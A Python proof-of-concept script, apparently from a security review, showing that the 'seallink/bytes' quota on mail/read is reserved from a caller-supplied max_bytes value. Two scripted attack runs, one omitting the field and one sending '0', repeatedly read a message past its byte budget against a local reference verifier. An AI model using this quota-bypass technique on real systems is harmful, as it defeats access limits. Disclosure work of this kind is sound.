#!/usr/bin/env python3
"""PoC (authz/quota): a seallink/bytes quota is debited by a caller-chosen number, not by the data released.

registry/constraints.json reserves `arguments.size_bytes or max_output_bytes or max_bytes or '1'`.
For mail/read (and mail/list) `max_bytes` is OPTIONAL, so the grantee simply omits it (reserve = 1)
or sends "0" (reserve = 0). Phase 1 has the server-observed size (actual_message_meta.size_bytes)
but never compares it with the reservation, and Phase 2 can only settle <= reserved. A 100-byte
budget therefore releases the same 69-byte message over and over.
"""
from __future__ import annotations

import copy
import json
import sys
from pathlib import Path

sys.dont_write_bytecode = True
root = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(root / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
TARGET = "mailbox:id/alice:work"
QKEY = f"seallink/bytes|{TARGET}|bytes|term"
PROSE = [
    "registry/constraints.json:81   seallink/bytes reserve_formula: parse_uint64_str(size_bytes or max_output_bytes or max_bytes or '1')",
    "registry/constraints.json:82   settlement: 0 <= actual <= reserve; actual > reserve refuses QUOTA_EXCEEDED (i.e. only AFTER the effect)",
    "spec/SPEC-06-grants-and-delegation.md:69   Phase 1 'computes the profile-defined maximum debit for every quota key consumed by the action'",
    "spec/SPEC-07-services-and-portability.md:85   quota kinds: 'rounding direction (always upward/conservative on reservation)'",
    "schemas/profile-mail.schema.json (MailReadArgs/MailListArgs)   max_bytes is optional; profiles/PROFILE-mail-v1.md:77 lists it only as a where-`range` argument",
    "tools/seallink_verifier.py:647-649   reserve = arguments.get('max_output_bytes') or ... or '1'; no comparison with actual_message_meta['size_bytes']",
]


def h32(label: str) -> str:
    return sl.sha256(f"poc-authz-bytes:{label}".encode()).hex()


def kp(label: str) -> dict:
    sk = sl.deterministic_privkey(label)
    return {"sk": sk, "x": sl.xonly_pubkey(sk), "c": sl.compressed_pubkey(sk)}


def spk(policy: dict) -> str:
    return sl.compile_script_policy(policy)[0].hex()


def main() -> int:
    vec = json.loads((root / "vectors" / "trace-01-mail-offline-revoke.json").read_text())
    alice_grant, alice_owner, host_rcpt, agent = kp("t1-alice-grant"), kp("t1-alice-owner"), kp("t1-host-receipt"), kp("t1-agent-req")
    g0 = vec["grant"]["object"]["payload"]
    assert g0["issuer"]["role_policy"]["pks"] == [alice_grant["x"]], "fixture key labels changed"
    mime_len = len(bytes.fromhex(vec["ledger_state"]["mime_bytes_hex"]))

    budget = 100
    gp = copy.deepcopy(g0)
    gp.pop("executor_ref")
    gp["executor"] = {"key": host_rcpt["x"], "name": "id/mail-host-a"}
    gp["capabilities"] = [{
        "action": "mail/read",
        "quotas": [{"kind": "seallink/bytes", "max": str(budget), "resource": TARGET, "unit": "bytes", "window": "term"}],
        "target": TARGET,
        "where": {"folder": {"in": ["Invoices"]}},
    }]
    gp["revocation"]["seal"]["txid"] = h32("seal")
    env = sl.sign_envelope(gp, [alice_grant["sk"]])
    gid, itx = sl.object_id(gp), h32("itx")
    chain = copy.deepcopy(vec["initial_chain_state"])
    seal = gp["revocation"]["seal"]
    chain["txs"][seal["txid"]] = {
        "confirmed_height": 749995,
        "inputs": [sv.make_segwit_input(h32("fund"), 0)],
        "outputs": {"0": {"script_pubkey_hex": spk(seal["script_policy"])}, "1": {"script_pubkey_hex": spk({"kind": "key", "pk": alice_owner["c"]})}},
    }
    prep = {"genesis": GENESIS, "grant_content_addr": sl.content_addr(env), "grant_id": gid, "type": "seallink-issuance/1"}
    chain["txs"][itx] = {
        "confirmed_height": 749998,
        "inputs": [sv.make_segwit_input(seal["txid"], 1)],
        "opreturn_hex": sl.encode_opreturn(0x01, sl.signing_digest(prep).hex(), 0x00).hex(),
        "outputs": {},
    }
    bundle = {
        "grants": [env],
        "manifests": copy.deepcopy(vec["initial_chain_state"]["manifests"]),
        "recipient_auth_proof": vec["ledger_state"]["recipient_auth_proof"],
        "recipient_manifest": vec["ledger_state"]["recipient_manifest"],
    }
    exec_cfg = vec["executor_config"]
    meta = {"folder": "Invoices", "sender_domain": "vendor.example", "size_bytes": str(mime_len)}  # server-observed stored message
    v = sv.Tier1Verifier()
    ch = sv.ChainView(chain)

    def read(journal: sv.FencedJournal, n: int, extra: dict) -> sv.VerifierResult:
        payload = {
            "action": "mail/read",
            "arguments": {"folder": "Invoices", "message_id": "msg-2026-001", **extra},
            "executor": {"key": host_rcpt["x"], "name": "id/mail-host-a"},
            "exp": 1795220300, "genesis": GENESIS, "iat": 1795220000, "network": "main", "nonce": h32(f"n{n}"),
            "proof_path": [{"grant_id": gid, "issuance_txid": itx}], "target": TARGET, "type": "seallink-invocation/1",
        }
        return v.admit_and_reserve(sl.sign_envelope(payload, [agent["sk"]]), bundle, ch, journal, exec_cfg, actual_message_meta=meta)

    print("Violated / relevant rules:")
    for p in PROSE:
        print("  -", p)
    print()
    print(f"grant: mail/read with seallink/bytes budget = {budget} bytes (term); stored message size = {mime_len} bytes")

    j_honest = sv.FencedJournal.from_dict({"journal_id": h32("j-honest")})
    honest = [read(j_honest, 100 + i, {"max_bytes": str(mime_len)}) for i in range(2)]
    print(f"\ncontrol (honest max_bytes={mime_len}): read#1 {honest[0].verdict} {honest[0].refusal_code}, read#2 {honest[1].verdict} {honest[1].refusal_code}")

    j_omit = sv.FencedJournal.from_dict({"journal_id": h32("j-omit")})
    omit = [read(j_omit, i, {}) for i in range(20)]
    omit_ok = sum(r.verdict == "ADMIT" for r in omit)
    print(f"\nattack 1 (max_bytes omitted): {omit_ok}/20 reads ADMIT, reserved per read = {omit[0].journal_writes[0]['entry']['body']['reservations'][0]['amount']} byte")
    print(f"    bytes actually released: {omit_ok * mime_len}  |  quota debited: {j_omit.quotas_used.get((f'own:{gid}', QKEY, 'term'))} of {budget}")

    j_zero = sv.FencedJournal.from_dict({"journal_id": h32("j-zero")})
    zero = [read(j_zero, 200 + i, {"max_bytes": "0"}) for i in range(20)]
    zero_ok = sum(r.verdict == "ADMIT" for r in zero)
    print(f"\nattack 2 (max_bytes = \"0\"): {zero_ok}/20 reads ADMIT, reserved per read = {zero[0].journal_writes[0]['entry']['body']['reservations'][0]['amount']} bytes")
    print(f"    bytes actually released: {zero_ok * mime_len}  |  quota debited: {j_zero.quotas_used.get((f'own:{gid}', QKEY, 'term'), 0)} of {budget}")

    print(f"\nexpected by prose : a {budget}-byte budget admits at most {budget // mime_len} read(s) of a {mime_len}-byte message (QUOTA_EXCEEDED afterwards)")
    print(f"actual            : {omit_ok} + {zero_ok} reads admitted; the budget is never exhausted by the data volume")
    ok = (
        honest[0].verdict == "ADMIT" and honest[1].refusal_code == "QUOTA_EXCEEDED"
        and omit_ok == 20 and zero_ok == 20
        and omit_ok * mime_len > budget
    )
    print()
    print("RESULT: CONFIRMED" if ok else "RESULT: NOT REPRODUCED")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
